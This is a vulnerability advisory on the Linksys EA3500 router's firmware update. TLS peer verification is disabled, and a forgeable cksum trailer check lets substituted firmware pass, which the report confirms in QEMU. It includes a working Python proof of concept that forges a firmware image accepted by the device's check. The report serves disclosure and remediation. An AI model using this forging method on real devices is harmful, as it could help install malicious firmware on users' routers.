# Linksys EA3500 — Improper Certificate Validation in Firmware Updates (CWE-295)

| | |
| --- | --- |
| **Submission Date** | 2026.10.21 |
| **Vendor** | Linksys |
| **Product** | EA3500 |
| **Version** | 1.1.40.162464 |
| **Firmware** | `FW_EA3500_1.1.40.162464_prod.SSA` (20,269,091 bytes) |
| **Firmware hash** | md5 `1cad864b59db18fc39e3173cec8dde98` · sha256 `06106e63e6a4ddc339a9eab0e3ff8aa9ee1795f590250ed7ca769d73d377bcdb` |
| **Download Link** | https://www.linksys.com/support-article/?articleNum=148365 |
| **Vendor status** | Product support status not verified. |

## Vulnerability Description

Linksys EA3500 firmware 1.1.40.162464 contains an improper certificate validation vulnerability in the OTA firmware update mechanism. The download thread `start_routine` (`0x1B19C`) in `fwupd` sets `curl_easy_setopt(handle, 64, 0)` before `curl_easy_perform`. Option 64 is `CURLOPT_SSL_VERIFYPEER`; setting it to 0 disables TLS peer certificate verification for the firmware download.

After the download, the same thread calls `/etc/init.d/service_autofwup.sh verify_linksys <file>`. The verification function `verify_linksys_header` checks only two things: the last 256 bytes must begin with `.LINKSYS.`, and the POSIX `cksum` of the first `len-256` bytes must match the value in that trailer. The `sign_type` and `signer` fields are read but never compared, and the `Checksum` returned by the update server is parsed and stored but never used for local verification.

An attacker who can intercept the firmware download can therefore return a crafted `.img` with a self-computed trailer. The device's post-download check accepts it; the download thread then proceeds to the flashing stage. The transport-authentication failure is the CWE-295 defect; the forgeable header check is an independent weakness that makes the substitution exploitable.

## Affected Component

| | |
| --- | --- |
| **Component** | `usr/sbin/fwupd` and `/etc/init.d/service_autofwup.sh` |
| **Update/download thread** | `fwupd` `start_routine` at `0x1B19C` |
| **Download setup** | `StartFirmwareUpdate` `sub_15400`, `FwUpdChecker::check` `sub_19CA0`, `FwUpdDownloader::perform` `sub_1A288` |
| **Post-download check** | `service_autofwup.sh` `verify_linksys_header` |
| **TLS configuration** | `curl_easy_setopt(handle, 64, 0)` → `CURLOPT_SSL_VERIFYPEER = 0` |

## Root Cause Analysis

The update chain has two independent trust failures:

1. **Transport.** `curl_easy_setopt(handle, 64, 0)` disables verification of the server's TLS certificate before `curl_easy_perform`. An HTTPS update therefore does not authenticate the update server. If the server-provided `DownloadURI` is plain HTTP, there is no TLS layer at all.
2. **Content acceptance.** `verify_linksys_header` accepts a file based on a public magic string and a `cksum` carried in the same attacker-supplied file. The trailer's `sign_type`/`signer` fields are read but never used, and the server-provided `Checksum` is stored but never compared with the downloaded bytes. A self-consistent trailer therefore passes.

```text
Automatic update trigger
  -> fwupd StartFirmwareUpdate sub_15400
  -> FwUpdChecker::check sub_19CA0
  -> parse response sub_19A0C / sub_188A8 (DownloadURI, Checksum, ...)
  -> RealDownloadManager::addJob sub_1BD0C -> thread start_routine @ 0x1B19C
     curl_easy_setopt(handle, 64, 0)             // CURLOPT_SSL_VERIFYPEER = 0
     curl_easy_perform(handle)                   // download the update
     system("/etc/init.d/service_autofwup.sh verify_linksys <file>")

  -> verify_linksys_header
     last 256 bytes start with ".LINKSYS." ?      // attacker writes this
     cksum(first len-256 bytes) == trailer field ? // attacker computes this
     sign_type / signer fields: read, never compared
     server Checksum field: never used
     -> exit 0 -> the caller proceeds to firmware installation
```

The root cause is that neither the update server nor the downloaded firmware is authenticated. The `cksum` is an error-detection code, not a digital signature.

## Static Analysis

The figure is an annotated Hex-Rays decompilation of `fwupd` (ARM) `start_routine` at `0x1B19C`, exported with IDA Pro 9.2.

![start_routine](../../screenshots/ida_box_uc-003.png)

**Figure 1 — `fwupd` download thread disables TLS peer certificate verification.** The boxed block calls `curl_easy_setopt(v4, 64, 0)`, setting `CURLOPT_SSL_VERIFYPEER` to 0; the second boxed line performs the transfer with `curl_easy_perform`. The rest of the function invokes `/etc/init.d/service_autofwup.sh verify_linksys` after the download; that script is a header/`cksum` check, not a replacement for server authentication.

## Dynamic Verification

QEMU full-system emulation was run on the device's real rootfs (`armvirt`, `qemu-system-arm -M virt`). A crafted image with an arbitrary payload and a self-computed 256-byte trailer (`.LINKSYS.` magic at bytes 1–9, POSIX `cksum` at bytes 33–40) was checked by the real `verify_linksys_header`.

![QEMU verification](../../screenshots/qemu_raw_uc-003.png)

**Figure 2 — QEMU console output: the real `verify_linksys_header` accepts the crafted image.** The log shows the record counts from the script's `dd` and `cksum` stages and `verify_linksys_header EXIT=0` for a crafted non-Linksys image. Lines 127–138 of `logs/boot_uc-003_linksys.log` are the preserved excerpt. The QEMU test exercised the post-download header check only; `fwupd`, the update server, and TLS were not run.

## Proof of Concept

**Inputs and tools**

- Python 3 (standard library only) on the host.
- The target device (or the QEMU rootfs from Dynamic Verification) with the real `verify_linksys_header` function.
- The payload can be arbitrary bytes; the script below builds a deterministic test payload with the uImage magic followed by a repeated marker.

**Step 1 — craft the image**

The trailer is 256 bytes. `verify_linksys_header` reads `.LINKSYS.` from bytes 1–9 and the 8-hex-digit `cksum` from bytes 33–40; the other fields are parsed but not used in any decision.

```python
#!/usr/bin/env python3
from pathlib import Path

def posix_cksum(data: bytes) -> int:
    poly = 0x04C11DB7
    table = []
    for i in range(256):
        c = i << 24
        for _ in range(8):
            c = (((c << 1) ^ poly) if c & 0x80000000 else (c << 1)) & 0xFFFFFFFF
        table.append(c)
    crc = 0
    for b in data:
        crc = ((crc << 8) & 0xFFFFFFFF) ^ table[((crc >> 24) ^ b) & 0xFF]
    n = len(data)
    while n:
        crc = ((crc << 8) & 0xFFFFFFFF) ^ table[((crc >> 24) ^ (n & 0xFF)) & 0xFF]
        n >>= 8
    return (~crc) & 0xFFFFFFFF

payload = b"\x27\x05\x19\x56" + (b"LINKSYS-ATTACKER-FIRMWARE-" * 300)[:7248]
assert len(payload) == 7252

trailer = bytearray(b"X" * 256)
trailer[0:9] = b".LINKSYS."
trailer[9:11] = b"01"
trailer[11:16] = b"00256"
trailer[16:17] = b"9"
trailer[17:25] = b"XXXXXXXX"
trailer[32:40] = f"{posix_cksum(payload):08X}".encode("ascii")

image = payload + bytes(trailer)
Path("evil.img").write_bytes(image)
print("cksum", f"{posix_cksum(payload):08X}")
print("image size", len(image))
```

Expected output:

```text
cksum 26D70871
image size 7508
```

**Step 2 — run the real verification function**

Place the image at `/evil.img` in the target root filesystem. The real firmware calls the script as `/etc/init.d/service_autofwup.sh verify_linksys /evil.img`; in the lab QEMU rootfs the function was loaded from the extracted function script and called directly:

```sh
. /verify_func.sh
verify_linksys_header /evil.img
echo "verify_linksys_header EXIT=$?"
```

Expected output:

```text
256+0 records in
256+0 records out
1+0 records in
1+0 records out
verify_linksys_header EXIT=0
```

The lab QEMU boot command was:

```sh
qemu-system-arm -M virt -cpu cortex-a15 -m 256 -nographic \
  -kernel armvirt32-zImage \
  -drive file=linksys_rootfs.ext2,format=raw,if=virtio \
  -append "root=/dev/vda rw rootwait console=ttyAMA0 init=/demo_init.sh"
```

The generated image was checked against the real `verify_linksys_header` in the lab QEMU rootfs and returned `EXIT=0`. The check does not verify a vendor signature; it only confirms the self-consistent `.LINKSYS.` trailer and `cksum`.

## Impact

An attacker who can intercept the OTA download (for example via DNS, the same LAN, an upstream route, or a plain-HTTP `DownloadURI`) can return an arbitrary `.img` with a matching trailer. The device's post-download check returns 0; following the decompiled control flow, the image is then passed to the installation stage. Because the download thread disables `CURLOPT_SSL_VERIFYPEER`, HTTPS does not prevent the substitution.

The prerequisite is the ability to intercept the download between the device and the update server. No live man-in-the-middle or end-to-end OTA test was performed.

Researcher CVSS 3.1 estimate: `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.1) for an attacker on the download path; if the attacker is LAN-only, `AV:A` gives 7.5.

## Suggested Fix

- Enable `CURLOPT_SSL_VERIFYPEER` and `CURLOPT_SSL_VERIFYHOST` in the download thread.
- Verify a real vendor signature over the downloaded image instead of a `cksum`; do not accept an unsigned header.
- Bind the server-provided `Checksum` to the bytes that are actually written.
- Do not parse `sign_type`/`signer` without enforcing them.

## Verification Notes

- Static analysis covered `fwupd` and `verify_linksys_header` for firmware 1.1.40.162464. `CURLOPT_SSL_VERIFYHOST` was not separately assessed. Earlier and later firmware were not compared.
- The TLS finding (`CURLOPT_SSL_VERIFYPEER = 0`) is static; no live TLS handshake or man-in-the-middle capture was performed.
- QEMU exercised only the real `verify_linksys_header` on the crafted image. It did not exercise `fwupd`, the SOAP exchange, TLS, or the flash write; no physical device was flashed.

## Disclosure Timeline

| Date | Event |
| --- | --- |
| 2026.10.21 | The research team reports that it contacted Linksys and has received no reply. |
| 2026.10.21 | QEMU full-system verification completed |

*Coordinate with the product security team at Linksys before any public disclosure.*
